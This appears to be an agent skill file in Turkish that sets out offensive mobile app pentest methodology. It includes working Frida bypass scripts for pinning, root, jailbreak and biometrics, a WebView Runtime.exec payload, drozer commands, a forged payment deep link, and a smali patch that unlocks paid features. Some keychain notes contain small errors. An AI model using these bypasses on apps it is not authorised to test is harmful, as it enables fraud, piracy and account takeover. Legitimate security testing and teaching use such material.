---
name: offensive-mobile
description: "Mobil (Android + iOS) uygulama sızma testi metodolojisi. Statik analizi (Android için apktool/jadx, iOS için class-dump/Hopper/IDA), Frida ve Objection ile dinamik enstrümantasyonu, SSL pinning bypass stratejilerini, root/jailbreak tespiti bypass, deep-link / URL-scheme kötüye kullanımını, dışa açık bileşen saldırılarını (Android activities, services, providers, receivers; iOS XPC, URL schemes, universal links), güvensiz veri depolamayı (SharedPrefs, KeyStore yanlış kullanımı, NSUserDefaults, Keychain ACL bypass), IPC / Intent yönlendirmeyi, WebView zayıflıklarını (JavaScriptInterface, file:// erişimi), Firebase/AWS/Azure yanlış yapılandırma sızıntısını, mobil API testini, biyometrik/Face ID/Touch ID bypass, uygulama klonlama ve çalışma zamanı yamalamayı ve mobil malware/RAT analiz temellerini kapsar. Mobil pentest, bug bounty mobil triage veya app-store keşfi için kullanır."
---

# Mobil (Android + iOS) — Ofansif Test Metodolojisi

## Hızlı İş Akışı

1. Statik: IPA/APK'yı çek, derlemi geri çevir (decompile), kaynakları/dizeleri dök, uç noktaları tespit et
2. Dinamik: root'lu/jailbreak'li cihazda kur, Frida ile hook yap, TLS'i dinle
3. Dışa açık saldırı yüzeyini haritala: deep link'ler, URL şemaları, dışa açık bileşenler
4. Depolama / Keystore denetimi: sırlar nerede tutuluyor, onları ne koruyor
5. API: uygulamanın konuştuğu her backend senin kapsamındadır — web uygulaması gibi test et

---

## Laboratuvar Kurulumu

### Android
- Root'lu cihaz veya `userdebug` derlemeli **Genymotion** / Android Studio AVD
- Systemless root için **Magisk**; hook'lar için **LSPosed**; cihaz mimarisiyle eşleşen **Frida server**
- Magisk modülüyle (`MagiskTrustUserCerts`) sistem güvenilen CA ile **Burp / Mitmproxy**

### iOS
- Jailbreak'li cihaz (iOS sürümüne göre palera1n / checkra1n / Dopamine)
- **Frida** + **Objection** + **Filza** + **USB üzerinden SSH (iproxy 2222 22)**
- Burp CA: Ayarlar → Genel → Cihaz Yönetimi → Sertifika Güven Ayarları'ndan kurulur

---

## Statik Analiz

### Android

```bash
# Decode resources + smali
apktool d app.apk -o app

# Decompile to Java
jadx -d app_src app.apk

# Manifest review
xmllint --format app/AndroidManifest.xml | less
# Look for: android:exported="true", intent-filters, custom permissions, debuggable, allowBackup, networkSecurityConfig
```

```bash
# Secrets and endpoints
grep -rE '(https?://[a-z0-9.-]+|api[_-]?key|secret|token|firebase|amazonaws|appspot)' app_src/
grep -r "Log\.[dwief]" app_src/   # leftover debug logs

# Native libs
file app/lib/*/*.so
# RE in Ghidra/IDA; look for JNI_OnLoad and exported Java_* functions
```

### iOS

```bash
# Pull IPA from device
frida-ios-dump -o app.ipa "com.vendor.app"

# Or via App Store via 3rd-party tools (Apple Configurator with paid acct, etc.)
unzip app.ipa
# Decrypt if needed (jailbroken device): bagbak / clutch
bagbak com.vendor.app

# Class dump
class-dump-dyld -H Payload/App.app/App -o headers/
# Or for Swift symbols, use Hopper / IDA

# Strings / endpoints
strings -a Payload/App.app/App | grep -E '(https?://|key|secret|api)'
```

```bash
# Info.plist analysis
plutil -p Payload/App.app/Info.plist
# Look for: NSAppTransportSecurity exceptions, CFBundleURLTypes (URL schemes),
# associated-domains entitlements, UIFileSharingEnabled, ATS exemptions
```

---

## Dinamik Analiz ve Frida

### Yaygın Hook'lar

```javascript
// Bypass SSL pinning (Android — generic OkHttp/CertificatePinner/TrustManager)
Java.perform(() => {
  const X509TrustManager = Java.use('javax.net.ssl.X509TrustManager');
  const TrustManagerFactory = Java.use('javax.net.ssl.TrustManagerFactory');
  // ... full bypass scripts: codeshare.frida.re/@pcipolloni/universal-android-ssl-pinning-bypass-with-frida
});

// Bypass root detection
Java.perform(() => {
  const File = Java.use('java.io.File');
  File.exists.implementation = function () {
    const path = this.getAbsolutePath();
    if (path.includes('su') || path.includes('Magisk')) return false;
    return this.exists();
  };
});

// iOS — bypass jailbreak detection
const stat = Module.findExportByName(null, 'stat');
Interceptor.attach(stat, {
  onEnter(args) {
    const path = args[0].readUtf8String();
    if (/Cydia|jailbreak|substrate|frida/i.test(path)) {
      args[0] = Memory.allocUtf8String('/nonexistent');
    }
  }
});
```

### Objection (Frida tabanlı kısayollar)

```bash
objection -g com.vendor.app explore
# Then inside:
android sslpinning disable
android root disable
android hooking list activities
android intent launch_activity com.vendor.app/.SecretActivity
ios sslpinning disable
ios jailbreak disable
ios keychain dump
```

---

## SSL / TLS Trafiğini Ele Geçirme

### Android Network Security Config

Kendi sabitlenmiş (pinned) CA'sını zorlayan `<network-security-config>` içeren uygulama: `res/xml/network_security_config.xml` dosyasını düzenle, yeniden paketle:

```bash
apktool b app -o app-patched.apk
apksigner sign --ks debug.keystore app-patched.apk
```

Ya da Frida ile canlı bypass (tercih edilen — yeniden derlemeye gerek yok).

### iOS ATS / Pinning

Pinning için `SecTrustEvaluate*` / `NSURLSession` delegate metotlarına karşı Frida hook'ları kullan. Info.plist'teki ATS istisnaları (`NSAllowsArbitraryLoads`), pinning yoksa MITM'i önemsizleştirir.

---

## Dışa Açık / IPC Saldırı Yüzeyi

### Android — Dışa Açık Bileşenler

```bash
drozer console connect
> run app.package.attacksurface com.vendor.app
> run app.activity.start --component com.vendor.app .ExportedActivity \
    --extra string url 'javascript:alert(1)'
> run app.provider.query content://com.vendor.app.provider/secrets
```

Hedefler:
- `exported="true"` aktiviteler → başka bir uygulamadan çağır, kimlik doğrulamayı aş
- `grantUriPermissions` olmayan ContentProvider'lar → rastgele okuma
- `BOOT_COMPLETED` vb. özel işlemler yapan Receiver'lar
- Intent ekstralarıyla bağlanan Service'ler → komut enjeksiyonu

### Intent Yönlendirme / PendingIntent Hijack

```java
// Vulnerable: PendingIntent with implicit Intent given to untrusted app
PendingIntent.getActivity(this, 0, new Intent(), FLAG_MUTABLE)
// Attacker fills the empty Intent → action runs with victim app's identity
```

### iOS — URL Şemaları / Universal Linkler

```bash
# Open custom scheme (test from another app)
plutil -p Payload/App.app/Info.plist | grep -A 5 CFBundleURLTypes
# Then on device:
xcrun simctl openurl booted "vendorapp://payment?to=ATTACKER&amount=9999"
```

Universal Linkler: bağlantılı alan adındaki `apple-app-site-association` dosyasını kontrol et — o alandaki açık yönlendirme (open redirect) → universal-link iddiası → uygulama içi webview geçişine yol açar.

### iOS XPC / Mach Servisleri

`launchctl list | grep com.vendor`, uygulamanın launch servislerini sayımlar. Doğru audit-token doğrulaması olmayan XPC handler'lar herhangi bir süreçten mesaj kabul eder.

---

## Güvensiz Veri Depolama

### Android

```bash
# On device (root), pull app data
adb shell "su -c 'tar -cz /data/data/com.vendor.app'" > app_data.tgz
```

İncele:
- `shared_prefs/*.xml` — düz metin tercihleri
- `databases/*.db` — SQLite (dökmek için `sqlite3` kullan)
- `files/` — rastgele yazılmış dosyalar
- `cache/` ve dış depolama (`sdcard/Android/data/...`) — çoğu zaman uygulamalar arası okunabilir

### Android Keystore Yanlış Kullanımı

- `setUserAuthenticationRequired(true)` olmadan oluşturulan anahtarlar → süreç çalıştığı sürece herhangi bir zamanda kullanılabilir
- Yeniden kullanılan IV ile AES-GCM (geliştiriciler IV'ü sık sık sabit kodlar)
- Düzgün dolgu (padding) olmayan RSA (PKCS1 v1.5 vs OAEP)

### iOS Keychain

```bash
# Objection
ios keychain dump
# Look for kSecAttrAccessible values:
#   AlwaysThisDeviceOnly  → readable when phone locked (bad for secrets)
#   WhenUnlocked          → standard
#   AlwaysThisDeviceOnly  → bypasses screen lock
```

iOS Data Protection sınıfları: NSFileProtectionNone dosyaları, kilitliyken bile jailbreak'li cihazda okunabilir.

---

## WebView Zayıflıkları

### Android `addJavascriptInterface`

Uygulama, yansıtma (reflection) yetili nesnelerle bir JS köprüsü açıyorsa, yüklenen herhangi bir sayfadaki JS = keyfi Java metot çağrımı demektir.

```javascript
// In a page loaded by the WebView
JSBridge.getClass().forName('java.lang.Runtime')
  .getMethod('exec', String).invoke(JSBridge.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null), 'id')
```

### file:// ve Content://

`setAllowFileAccessFromFileURLs(true)` içeren WebView + kullanıcının açtığı bir HTML eki → uygulamanın erişebildiği herhangi bir dosyayı okur.

### iOS WKWebView

- `WKWebViewConfiguration.preferences.javaScriptCanOpenWindowsAutomatically`
- `wkScriptMessageHandler` açılmışsa — Android ile aynı JS köprüsü kaygısı
- `loadFileURL` ile dosya URL yüklemesi ve geniş `allowingReadAccessTo` dizini

---

## Biyometrik / Kimlik Doğrulama Bypass

### Android BiometricPrompt

Kriptografik işlemi kimlik doğrulamaya **bağlamayan** BiometricPrompt kullanan uygulamalar, sonuç callback'ini hook ederek aşılabilir.

```javascript
Java.perform(() => {
  const Cb = Java.use('androidx.biometric.BiometricPrompt$AuthenticationCallback');
  Cb.onAuthenticationSucceeded.implementation = function (r) {
    return this.onAuthenticationSucceeded(r);  // accept whatever
  };
  Cb.onAuthenticationFailed.implementation = function () { /* ignore */ };
});
```

### iOS LAContext

`evaluatePolicy(.deviceOwnerAuthenticationWithBiometrics)` — uygulama, biyometrike bağlı bir Keychain öğesi kullanmadan boolean sonucuna güveniyorsa, bunu değiştirilip aşılabilir.

```javascript
const LAContext = ObjC.classes.LAContext;
Interceptor.attach(LAContext['- evaluatePolicy:localizedReason:reply:'].implementation, {
  onEnter(args) {
    const cb = new ObjC.Block(args[4]);
    const orig = cb.implementation;
    cb.implementation = function(success, err) { orig.call(this, true, NULL); };
  }
});
```

Geliştirici tarafındaki iyileştirme, Keychain'de **biyometriye bağlı anahtar** kullanmaktır — yukarıdaki bypass anahtar erişimi sağlamaz.

---

## Firebase / Bulut Yanlış Yapılandırması (en yüksek isabet oranı)

### Firebase Realtime DB (hâlâ yaygın)

URL'yi uygulamadan çek:

```bash
strings app.apk | grep -E "https://[a-z0-9-]+\.firebaseio\.com"
# Test for unauth read
curl https://target-app.firebaseio.com/.json
# If returns data → unauth read
```

### Firestore

`allow read, write: if true;` olarak yanlış yapılandırılmış kurallar — uygulamanın REST çağrılarında görünür. Anon SDK veya doğrudan REST ile test et.

### S3 / GCS / Azure Blob

API yanıtındaki imzasız URL'ler veya uygulama paketinden tahmin edilebilir bucket adları — public-read, public-write, ACL test et.

### Gömülü API Anahtarları

Google Maps anahtarında düzgün kısıtlama var mı? Stripe publishable mı secret mı? Twilio? Düz metin AWS erişim anahtarları (hâlâ oluyor) → bulut ele geçirme.

```bash
truffleHog filesystem app_src/
gitleaks detect --source app_src/
```

---

## Mobil API Testi

Backend bir web uygulamasıyla aynıdır — uç noktaları çıkardıktan sonra web/API metodolojisine geç. Mobile özgü olanlar:

- **Cihaza bağlı başlıklar** (`X-Device-ID`, `X-App-Version`, `X-Signature`) çoğu zaman istemci tarafında hesaplanabilir. Algoritmayı binary'den çıkar.
- **İstek imzalama (signing)**: anahtarı uygulamaya gömülü HMAC → oyun bitti, her şeyi imzala.
- **Yalnızca mobil uç noktalar**: "uygulama kimlik doğrulaması arkasında" olduğu için hız sınırını (rate limiting) atlayanlar
- **Hâlâ canlı eski API sürümleri**: `/api/v1/...` yeni uygulamadan çekildi, sunucu daha zayıf kimlik doğrulamasla hâlâ hizmet veriyor.
- **Push bildirim konuları**: `/topics/<tahmin edilebilir>` konusuna abone olmak, başkalarına ait mesajları alabilir (Firebase Messaging).

---

## Uygulama Kurcalama ve Yeniden Paketleme

```bash
# Patch a check (e.g. premium=true)
# Smali edit
sed -i 's/return-void/const\/4 v0, 0x1\n    return v0/' app/smali/com/vendor/Premium.smali
apktool b app -o patched.apk
apksigner sign --ks debug.keystore patched.apk
adb install -r patched.apk
```

Ticari bypass'lar için **LSPosed modülü** kullan; böylece özgün APK'nın değişmemesi, yeniden paketlenmiş varyantları kilitleyen imza kontrollerini aşar.

---

## iOS'e Özgü

### Entitlements

```bash
codesign -d --entitlements - Payload/App.app/App
```

Şunlara bak: `keychain-access-groups` (uygulamalar arası keychain), `com.apple.security.application-groups` (paylaşılan konteynerler), `com.apple.developer.associated-domains` (universal linkler), özel entitlements (nadir).

### Diğer Uygulamalardan URL Şemaları

```objc
[[UIApplication sharedApplication] openURL:[NSURL URLWithString:@"vendorapp://..."]];
```

Herhangi bir uygulama, kayıtlı herhangi bir URL şemasını çağırabilir. Göndereni doğrulayan var mı? Çoğu Doğrulamaz.

### Uygulama Grupları Paylaşılan Konteyneri

```
/private/var/mobile/Containers/Shared/AppGroup/<UUID>/
```

Aynı satıcının birden çok uygulaması paylaşır — buradaki sırlar uygulama sınırını aşar.

---

## Tespit / Savunmacı Görüşü

| Dedektör | Bypass |
|----------|--------|
| Frida server tespiti (27042 portu açık) | frida-server'ı başka portta çalıştır, `frida -H` kullan |
| `/sbin/magisk` üzerinden Magisk tespiti | Magisk Hide / DenyList |
| Emülatör tespiti | Gerçek cihazda çalıştır, veya `Build.FINGERPRINT` vb. stub'la |
| iOS jailbreak tespiti (dosya varlığı) | Frida hook `stat` / `fopen` / `dlopen` |
| Anti-debug `ptrace(PT_DENY_ATTACH)` | Frida-stalker tabanlı veya çekirdek yaması |
| Sertifika pinning | Frida evrensel pinning bypass |
| Uygulama doğrulama (Play Integrity / DeviceCheck) | Zor — genellikle sunucu tarafı bypass veya attestation token relay gerektirir |

---

## Tatbikat Kontrol Listesi

```
[ ] Pull IPA/APK from device
[ ] Decompile / class-dump
[ ] Grep for endpoints, keys, tokens
[ ] Manifest / Info.plist review
[ ] Static-find exported components, deep links, URL schemes
[ ] Install on rooted/jailbroken; configure Frida
[ ] Bypass pinning, MITM all traffic
[ ] Test every API the app calls (web methodology)
[ ] Test exported components from another app / drozer / runtime
[ ] Inspect on-device storage (sharedprefs, sqlite, keychain)
[ ] Test biometric flows for unbound auth
[ ] Test deep links / URL schemes for auth bypass / open redirect / IDOR
[ ] Cloud config: Firebase rules, S3 buckets, signed URLs
[ ] Push topics / subscription model
[ ] Device-binding / signing scheme analysis
```

---

## Temel Kaynaklar

- OWASP MASTG (Mobil Uygulama Güvenliği Test Rehberi)
- OWASP MASVS — doğrulama standardı
- Frida CodeShare — kullanıma hazır hook'lar için codeshare.frida.re
- Otomatik triage için mobile-security-framework / MobSF
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/mobile.md
